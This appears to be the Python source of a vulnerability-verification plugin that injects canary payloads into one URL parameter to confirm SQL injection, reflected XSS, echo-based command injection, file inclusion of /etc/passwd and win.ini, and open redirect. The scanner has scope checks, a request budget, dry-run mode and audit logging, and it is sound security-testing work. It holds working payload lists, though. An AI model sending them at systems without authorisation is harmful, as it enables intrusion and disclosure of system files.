"""Webverify plugin -- non-destructive PoC verification of one parameter.

Ported to the saber contract from tooltest/modules/exploit.py (the operator's
own CLI toolkit). The target is a single URL carrying a PAYLOAD placeholder in
one parameter value (e.g. http://host/search?q=PAYLOAD). Every probe
substitutes a canary payload into that placeholder and looks for proof that
the parameter is injectable:

- SQLi: database error signatures, boolean response-size delta, and time-based
  SLEEP/WAITFOR/pg_sleep delays measured against the response clock
- Reflected XSS: marker-wrapped payloads; only payloads whose HTML
  metacharacters come back unescaped count as confirmed
- Command injection: an echo marker whose post-expansion spelling proves a
  shell ran the payload. A body still containing the raw payload spelling is
  a reflection and is explicitly NOT reported as execution
- LFI / path traversal: content markers of /etc/passwd and win.ini only
  (plus the php://filter base64 re-encoding), never a write or binary read
- Open redirect: a Location header pointing at the canonical canary domain,
  read from the 3xx itself with redirect following disabled

risk_level is "active" because probes do send payload-bearing GETs at the
target. They stay non-destructive by construction: error text, echoed
markers, measured delay and stock config-file reads. Nothing is written, no
credential is attempted, and no destructive SQL (DROP/UPDATE/DELETE) is ever
sent. The per-target request budget (webverify_max_requests, 0 = uncapped)
bounds the blast radius, `webverify_families` selects which probe families
run (empty = all 5), and --dry-run records the full intent (payload list
and per-family request count) without producing any traffic.

Every request goes through the injectable HttpProvider, so tests never touch
the network, and the target passes the hard scope gate before the first
request is made.
"""

from __future__ import annotations

import base64
import re
import time
from dataclasses import dataclass
from typing import Any
from urllib.parse import quote

from ..core.evidence import Finding
from ..core.http import HttpProvider, HttpResponse, RealHttp
from ..core.plugin import ModuleContext, SaberPlugin

# Baseline canary substituted for PAYLOAD before any payload is sent: the
# parameter must reflect SOMETHING before reflection-based probes are useful.
MARKER = "ptkprobe"

# Open-redirect canary domain; only a Location to this host counts as proof.
CANARY_DOMAIN = "evil.example.com"

# Response-size delta (bytes) hinting that a boolean payload changed the
# result set. Same heuristic as the original tooltest module.
BOOLEAN_SIZE_DIFF = 50

# Base64 body slice inspected for the php://filter wrapper.
FILTER_BODY_SLICE = 4000

SQLI_PAYLOADS = [
    "'",
    '"',
    "')",
    "' OR '1'='1",
    "') OR ('1'='1",
    "1' AND '1'='1",
    "1 UNION SELECT NULL-- -",
    "1 UNION SELECT NULL,NULL-- -",
    "' UNION SELECT NULL-- -",
]

SQLI_ERRORS = [
    "sql syntax",
    "you have an error in your sql",
    "warning: mysql",
    "mysqli_",
    "mysql_",
    "oracle error",
    "ora-",
    "postgresql",
    "pg_query",
    "psql",
    "sqlite3",
    "sqlite_",
    "sqlstate",
    "incorrect syntax near",
    "unclosed quotation mark",
    "syntax error at or near",
    "odbc sql server driver",
    "sql server error",
    "invalid query",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    '"><script>alert(1)</script>',
    "'><img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>",
    "javascript:alert(1)",
    "<iframe src=javascript:alert(1)>",
]

# The shell expands ${IFS} to a space and cmd strips the caret, so the
# EXECUTED output is "ptk probe" / "ptk|probe". A body that still contains the
# raw spellings below only echoed the payload back -- that is reflection, not
# execution, and must never be reported as command injection.
_CMDI_EXEC = re.compile(r"ptk\s+probe")
_CMDI_EXEC_WIN = re.compile(r"ptk\|probe")
_CMDI_RAW = ("ptk${IFS}probe", "ptk^|probe")

CMDI_PAYLOADS = [
    "; echo ptk${IFS}probe",
    "| echo ptk${IFS}probe",
    "&& echo ptk${IFS}probe",
    "|| echo ptk${IFS}probe",
    "$(echo ptk${IFS}probe)",
    "`echo ptk${IFS}probe`",
    "& echo ptk^|probe",
    "| echo ptk^|probe",
]

LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5cwindows%5cwin.ini",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
]

LFI_MARKS = [
    ("root:x:0:", "/etc/passwd (Linux)"),
    ("root:$", "/etc/passwd (Linux, hashed)"),
    ("[fonts]", "win.ini (Windows)"),
    ("[extensions]", "win.ini (Windows)"),
]

REDIRECT_PAYLOADS = [
    "https://evil.example.com/",
    "//evil.example.com/",
    "\\\\evil.example.com\\",
    "/\\evil.example.com/",
]


def _cmdi_hit(body: str) -> bool:
    """True only when the post-expansion marker is present AND the raw payload
    spelling is absent -- reflection must never read as execution."""
    if any(raw in body for raw in _CMDI_RAW):
        return False
    return bool(_CMDI_EXEC.search(body) or _CMDI_EXEC_WIN.search(body))


def _sub(url: str, payload: str, encode: bool = True) -> str:
    """Replace the PAYLOAD placeholder with one canary payload."""
    return url.replace("PAYLOAD", quote(payload, safe="") if encode else payload)


def _header(resp: HttpResponse, name: str) -> str:
    """Case-insensitive header read; providers do not normalize header case."""
    for key, value in (resp.headers or {}).items():
        if key.lower() == name.lower():
            return value
    return ""


@dataclass
class _Budget:
    """Per-target request accounting. `hit` is sticky once the cap is met;
    `sent`/`failed` let each family score only its own requests."""

    cap: int = 0  # 0 = uncapped
    sent: int = 0
    failed: int = 0
    hit: bool = False


class WebverifyPlugin(SaberPlugin):
    name = "webverify"
    risk_level = "active"  # sends payload-bearing requests at the target

    _UNSET: Any = object()

    def __init__(
        self,
        timeout_sec: Any = _UNSET,
        sleep_sec: Any = _UNSET,
        time_threshold: Any = _UNSET,
        max_requests: Any = _UNSET,
        families: Any = _UNSET,
        http: HttpProvider | None = None,
    ) -> None:
        """`http` is injected so tests run without a network. Timeout, sleep
        length, time threshold, request budget and family selection fall back
        to GuardrailConfig unless set here. `families` (list of family names,
        None or empty = all) keeps a single-family probe — e.g. redirect-only,
        4 requests — from having to pay for the unrelated families first."""
        self._explicit = not (
            timeout_sec is self._UNSET
            and sleep_sec is self._UNSET
            and time_threshold is self._UNSET
            and max_requests is self._UNSET
            and families is self._UNSET
        )
        self.timeout_sec = 15 if timeout_sec is self._UNSET else int(timeout_sec)
        self.sleep_sec = 5 if sleep_sec is self._UNSET else int(sleep_sec)
        self.time_threshold = (
            4.0 if time_threshold is self._UNSET else float(time_threshold)
        )
        self.max_requests = 0 if max_requests is self._UNSET else int(max_requests)
        self.families = None if families is self._UNSET else [str(f) for f in families]
        self.http: HttpProvider = http if http is not None else RealHttp()

    # ---------- helpers ----------

    def _time_payloads(self) -> list[str]:
        """Time-based SQLi payloads, sized from the configured sleep length."""
        s = self.sleep_sec
        return [
            f"1 AND SLEEP({s})-- -",
            f"1' AND SLEEP({s})-- -",
            f"1) AND SLEEP({s})-- -",
            f"'; WAITFOR DELAY '0:0:{s}'-- -",
            f"1 AND pg_sleep({s})-- -",
        ]

    def _record(
        self,
        ctx: ModuleContext,
        target: str,
        severity: str,
        title: str,
        evidence: dict[str, Any],
    ) -> dict[str, Any]:
        ctx.evidence.record_finding(
            Finding(
                module=self.name,
                target=target,
                severity=severity,
                title=title,
                evidence=evidence,
            )
        )
        return evidence

    def _fetch(
        self,
        budget: _Budget,
        url: str,
        ctx: ModuleContext,
        target: str,
        follow_redirects: bool = True,
    ) -> HttpResponse | None:
        """One request, budget-guarded. None means "not answered": either the
        per-target cap was reached (audited once) or the provider failed
        (audited per request). Connection-level failures (status 0) come back
        as a normal HttpResponse for the caller to classify."""
        if budget.cap and budget.sent >= budget.cap:
            if not budget.hit:
                budget.hit = True
                ctx.evidence.audit(
                    actor=self.name,
                    action="webverify.budget",
                    target=target,
                    detail={"cap": budget.cap, "sent": budget.sent},
                )
            return None
        budget.sent += 1
        try:
            resp = self.http.get(
                url, timeout=float(self.timeout_sec), follow_redirects=follow_redirects
            )
        except Exception as exc:  # a flaky provider must not kill the run
            budget.failed += 1
            ctx.evidence.audit(
                actor=self.name,
                action="webverify.probe_failed",
                target=target,
                detail={"url": url, "error": str(exc)},
            )
            return None
        if resp.status == 0:
            budget.failed += 1
            ctx.evidence.audit(
                actor=self.name,
                action="webverify.probe_failed",
                target=target,
                detail={"url": url, "error": resp.error},
            )
        return resp

    @staticmethod
    def _status(failed: int, sent: int, parts: list[str]) -> str:
        if sent and failed == sent:
            return "unreachable"
        return ",".join(parts) if parts else "clean"

    # ---------- families (one canary payload per request) ----------

    def _sqli(
        self, target: str, ctx: ModuleContext, budget: _Budget
    ) -> tuple[str, list[dict[str, Any]]]:
        sent0, failed0 = budget.sent, budget.failed
        base = self._fetch(budget, _sub(target, MARKER), ctx, target)
        if base is None:
            return ("budget" if budget.hit else "unreachable"), []
        if base.status == 0:
            return self._status(budget.failed - failed0, budget.sent - sent0, []), []
        base_len = len(base.body or "")
        base_status = base.status

        err_payloads: list[str] = []
        err_marks: set[str] = set()
        bool_sizes: dict[str, int] = {}
        for payload in SQLI_PAYLOADS:
            r = self._fetch(budget, _sub(target, payload), ctx, target)
            if r is None:
                break
            if r.status == 0:
                continue
            low = (r.body or "").lower()
            hits = sorted({e for e in SQLI_ERRORS if e in low})
            if hits:
                err_payloads.append(payload)
                err_marks.update(hits)
            elif (
                r.status == base_status
                and abs(len(r.body or "") - base_len) > BOOLEAN_SIZE_DIFF
            ):
                bool_sizes[payload] = len(r.body or "")

        timed: dict[str, float] = {}
        for payload in self._time_payloads():
            start = time.monotonic()
            r = self._fetch(budget, _sub(target, payload), ctx, target)
            elapsed = time.monotonic() - start
            if r is None:
                break
            if r.status == 0:
                continue
            if elapsed >= self.time_threshold:
                timed[payload] = round(elapsed, 2)

        findings: list[dict[str, Any]] = []
        parts: list[str] = []
        if err_payloads:
            parts.append(f"error:{len(err_payloads)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "high",
                    "webverify: error-based SQL injection confirmed",
                    {
                        "family": "sqli.error_based",
                        "url": target,
                        "payloads": err_payloads,
                        "markers": sorted(err_marks),
                    },
                )
            )
        if bool_sizes:
            parts.append(f"boolean:{len(bool_sizes)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "low",
                    "webverify: possible boolean-based SQLi (response size changed)",
                    {
                        "family": "sqli.boolean",
                        "url": target,
                        "payloads": bool_sizes,
                        "baseline_bytes": base_len,
                    },
                )
            )
        if timed:
            parts.append(f"time:{len(timed)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "high",
                    "webverify: time-based SQL injection confirmed",
                    {
                        "family": "sqli.time_based",
                        "url": target,
                        "delays": timed,
                        "threshold": self.time_threshold,
                    },
                )
            )
        if budget.hit:
            parts.append("budget")
        return self._status(
            budget.failed - failed0, budget.sent - sent0, parts
        ), findings

    def _xss(
        self, target: str, ctx: ModuleContext, budget: _Budget
    ) -> tuple[str, list[dict[str, Any]]]:
        sent0, failed0 = budget.sent, budget.failed
        base = self._fetch(budget, _sub(target, MARKER), ctx, target)
        if base is None:
            return ("budget" if budget.hit else "unreachable"), []
        if base.status == 0:
            return self._status(budget.failed - failed0, budget.sent - sent0, []), []
        if MARKER not in (base.body or ""):
            # The parameter is not reflected at all: reflected XSS through it
            # is impossible, and no payload request is worth sending.
            return "no-reflection", []

        unescaped: list[str] = []
        encoded: list[str] = []
        for payload in XSS_PAYLOADS:
            marked = f"{MARKER}{payload}{MARKER}"
            r = self._fetch(budget, _sub(target, marked), ctx, target)
            if r is None:
                break
            if r.status == 0:
                continue
            body = r.body or ""
            if payload in body:
                # A payload without HTML metacharacters cannot be told apart
                # from text the app already escaped; only metacharacter
                # payloads unescaped are confirmations.
                if any(c in payload for c in "<>\"'"):
                    unescaped.append(payload)
                else:
                    encoded.append(payload)
            elif quote(payload, safe="") in body:
                encoded.append(payload)

        findings: list[dict[str, Any]] = []
        parts: list[str] = []
        if unescaped:
            parts.append(f"unescaped:{len(unescaped)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "high",
                    "webverify: reflected XSS - payload returned unescaped",
                    {"family": "xss.unescaped", "url": target, "payloads": unescaped},
                )
            )
        if encoded:
            parts.append(f"encoded:{len(encoded)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "info",
                    "webverify: parameter reflection needs a manual context check",
                    {"family": "xss.encoded", "url": target, "payloads": encoded},
                )
            )
        if budget.hit:
            parts.append("budget")
        return self._status(
            budget.failed - failed0, budget.sent - sent0, parts
        ), findings

    def _cmdi(
        self, target: str, ctx: ModuleContext, budget: _Budget
    ) -> tuple[str, list[dict[str, Any]]]:
        sent0, failed0 = budget.sent, budget.failed
        confirmed: list[str] = []
        for payload in CMDI_PAYLOADS:
            r = self._fetch(budget, _sub(target, payload), ctx, target)
            if r is None:
                break
            if r.status == 0:
                continue
            if _cmdi_hit(r.body or ""):
                confirmed.append(payload)

        findings: list[dict[str, Any]] = []
        parts: list[str] = []
        if confirmed:
            parts.append(f"executed:{len(confirmed)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "critical",
                    "webverify: command injection confirmed (echo marker executed)",
                    {"family": "cmdi.executed", "url": target, "payloads": confirmed},
                )
            )
        if budget.hit:
            parts.append("budget")
        return self._status(
            budget.failed - failed0, budget.sent - sent0, parts
        ), findings

    def _lfi(
        self, target: str, ctx: ModuleContext, budget: _Budget
    ) -> tuple[str, list[dict[str, Any]]]:
        # LFI payloads carry their own encodings, so they are substituted raw.
        sent0, failed0 = budget.sent, budget.failed
        by_desc: dict[str, list[str]] = {}
        for payload in LFI_PAYLOADS:
            r = self._fetch(budget, _sub(target, payload, encode=False), ctx, target)
            if r is None:
                break
            if r.status == 0:
                continue
            body = r.body or ""
            desc = ""
            for mark, candidate in LFI_MARKS:
                if mark in body:
                    desc = candidate
                    break
            if not desc and payload.startswith("php://"):
                try:
                    decoded = base64.b64decode(
                        body[:FILTER_BODY_SLICE], validate=True
                    ).decode("utf-8", "ignore")
                except ValueError:
                    decoded = ""
                for mark, candidate in LFI_MARKS:
                    if mark in decoded:
                        desc = f"{candidate} (via php://filter)"
                        break
            if desc:
                by_desc.setdefault(desc, []).append(payload)

        findings: list[dict[str, Any]] = []
        parts: list[str] = []
        if by_desc:
            for desc, payloads in by_desc.items():
                findings.append(
                    self._record(
                        ctx,
                        target,
                        "high",
                        f"webverify: LFI - {desc} readable",
                        {
                            "family": "lfi.read",
                            "url": target,
                            "payloads": payloads,
                            "content": desc,
                        },
                    )
                )
            parts.append(f"read:{len(by_desc)}")
        if budget.hit:
            parts.append("budget")
        return self._status(
            budget.failed - failed0, budget.sent - sent0, parts
        ), findings

    def _redirect(
        self, target: str, ctx: ModuleContext, budget: _Budget
    ) -> tuple[str, list[dict[str, Any]]]:
        # Read the 3xx itself: redirect following must be off or the probe
        # would follow the canary away from the target and lose the header.
        sent0, failed0 = budget.sent, budget.failed
        confirmed: list[str] = []
        locations: list[str] = []
        for payload in REDIRECT_PAYLOADS:
            r = self._fetch(
                budget,
                _sub(target, payload, encode=False),
                ctx,
                target,
                follow_redirects=False,
            )
            if r is None:
                break
            if r.status == 0:
                continue
            location = _header(r, "Location")
            if CANARY_DOMAIN in location:
                confirmed.append(payload)
                if location not in locations:
                    locations.append(location)

        findings: list[dict[str, Any]] = []
        parts: list[str] = []
        if confirmed:
            parts.append(f"redirected:{len(confirmed)}")
            findings.append(
                self._record(
                    ctx,
                    target,
                    "medium",
                    "webverify: open redirect to arbitrary external domain",
                    {
                        "family": "redirect.open",
                        "url": target,
                        "payloads": confirmed,
                        "locations": locations,
                    },
                )
            )
        if budget.hit:
            parts.append("budget")
        return self._status(
            budget.failed - failed0, budget.sent - sent0, parts
        ), findings

    # ---------- recommendations ----------

    @staticmethod
    def _recommendations(findings: list[dict[str, Any]]) -> list[str]:
        families = {f["family"] for f in findings}
        recs: list[str] = []
        if families & {"sqli.error_based", "sqli.boolean", "sqli.time_based"}:
            recs.append(
                "Use parameterized queries / prepared statements and "
                "validate input at the boundary"
            )
        if "xss.unescaped" in families:
            recs.append(
                "Output-encode the reflected parameter (context-aware "
                "escaping); add a strict CSP as mitigation"
            )
        if "cmdi.executed" in families:
            recs.append(
                "Keep user input out of shell invocations; use "
                "argument arrays and an allowlist when shelling out "
                "is unavoidable"
            )
        if "lfi.read" in families:
            recs.append(
                "Normalize and allowlist file paths server-side; keep "
                "request parameters out of path resolution"
            )
        if "redirect.open" in families:
            recs.append(
                "Validate redirect targets against a server-side allowlist of hosts"
            )
        return recs

    # ---------- main ----------

    def run(self, targets: list[str], ctx: ModuleContext) -> dict[str, Any]:
        if not self._explicit:
            self.timeout_sec = ctx.config.webverify_timeout_sec
            self.sleep_sec = ctx.config.webverify_sleep_sec
            self.time_threshold = ctx.config.webverify_time_threshold
            self.max_requests = ctx.config.webverify_max_requests
            self.families = ctx.config.webverify_families or None

        all_families = [
            ("sqli", self._sqli),
            ("xss", self._xss),
            ("cmdi", self._cmdi),
            ("lfi", self._lfi),
            ("redirect", self._redirect),
        ]
        family_counts = {
            "sqli": 1 + len(SQLI_PAYLOADS) + len(self._time_payloads()),
            "xss": 1 + len(XSS_PAYLOADS),
            "cmdi": len(CMDI_PAYLOADS),
            "lfi": len(LFI_PAYLOADS),
            "redirect": len(REDIRECT_PAYLOADS),
        }
        if self.families is not None:
            unknown = [
                f for f in self.families if f not in {name for name, _ in all_families}
            ]
            if unknown:
                ctx.evidence.audit(
                    actor=self.name,
                    action="webverify.invalid_families",
                    target=",".join(targets),
                    detail={
                        "unknown": unknown,
                        "known": [name for name, _ in all_families],
                    },
                )
                results = []
                for target in targets:
                    reason = (
                        f"unknown family name(s): {', '.join(unknown)}; "
                        f"known: {', '.join(name for name, _ in all_families)}"
                    )
                    results.append(
                        {
                            "target": target,
                            "findings": [],
                            "checks": {},
                            "recommendations": [],
                            "error": reason,
                        }
                    )
                return {"module": self.name, "results": results}
            selected = [
                (name, fn) for name, fn in all_families if name in set(self.families)
            ]
        else:
            selected = all_families
        results: list[dict[str, Any]] = []
        for target in targets:
            decision = ctx.scope.check(target)
            if not decision:
                ctx.evidence.audit(
                    actor=self.name,
                    action="target.skipped",
                    target=target,
                    detail={"reason": decision.reason},
                )
                continue

            # webverify wants ONE injectable URL: a scheme plus the PAYLOAD
            # placeholder in a parameter value. Anything else is a usage
            # error, reported honestly and without any traffic.
            if "://" not in target or "PAYLOAD" not in target:
                reason = (
                    "target must be a URL with a PAYLOAD placeholder "
                    "in one parameter value "
                    "(e.g. http://host/search?q=PAYLOAD)"
                )
                ctx.evidence.audit(
                    actor=self.name,
                    action="webverify.invalid_target",
                    target=target,
                    detail={"reason": reason},
                )
                results.append(
                    {
                        "target": target,
                        "findings": [],
                        "checks": {},
                        "recommendations": [],
                        "error": reason,
                    }
                )
                continue

            if ctx.dry_run:
                counts = {name: family_counts[name] for name, _ in selected}
                ctx.evidence.audit(
                    actor=self.name,
                    action="webverify.dry_run",
                    target=target,
                    detail={
                        "url": target,
                        "would_fetch": _sub(target, MARKER),
                        "payloads": counts,
                        "max_requests": self.max_requests,
                    },
                )
                results.append(
                    {
                        "target": target,
                        "findings": [],
                        "checks": {},
                        "recommendations": [],
                        "dry_run": True,
                    }
                )
                continue

            budget = _Budget(cap=self.max_requests)
            ctx.evidence.audit(
                actor=self.name,
                action="webverify.start",
                target=target,
                detail={
                    "url": target,
                    "timeout_sec": self.timeout_sec,
                    "sleep_sec": self.sleep_sec,
                    "time_threshold": self.time_threshold,
                    "max_requests": self.max_requests,
                    "families": [n for n, _ in selected],
                },
            )
            checks: dict[str, str] = {}
            findings: list[dict[str, Any]] = []
            try:
                for name, fn in selected:
                    try:
                        status, found = fn(target, ctx, budget)
                        checks[name] = status
                        findings += found
                    except Exception as exc:
                        # One family dying must not kill the rest of the run.
                        ctx.evidence.audit(
                            actor=self.name,
                            action=f"{name}.error",
                            target=target,
                            detail={"error": str(exc)},
                        )
                        checks[name] = "error"
                recs = self._recommendations(findings)
                ctx.evidence.audit(
                    actor=self.name,
                    action="webverify.done",
                    target=target,
                    detail={
                        "findings": len(findings),
                        "checks": checks,
                        "requests": budget.sent,
                    },
                )
                results.append(
                    {
                        "target": target,
                        "findings": findings,
                        "checks": checks,
                        "recommendations": recs,
                        "requests": budget.sent,
                    }
                )
            except Exception as exc:  # no target error escapes to the caller
                ctx.evidence.audit(
                    actor=self.name,
                    action="webverify.error",
                    target=target,
                    detail={"error": str(exc)},
                )
                results.append(
                    {
                        "target": target,
                        "findings": findings,
                        "checks": checks,
                        "recommendations": [],
                        "requests": budget.sent,
                        "error": str(exc),
                    }
                )
        return {"module": self.name, "results": results}


from ..core.registry import registry  # noqa: E402

registry.register(WebverifyPlugin())
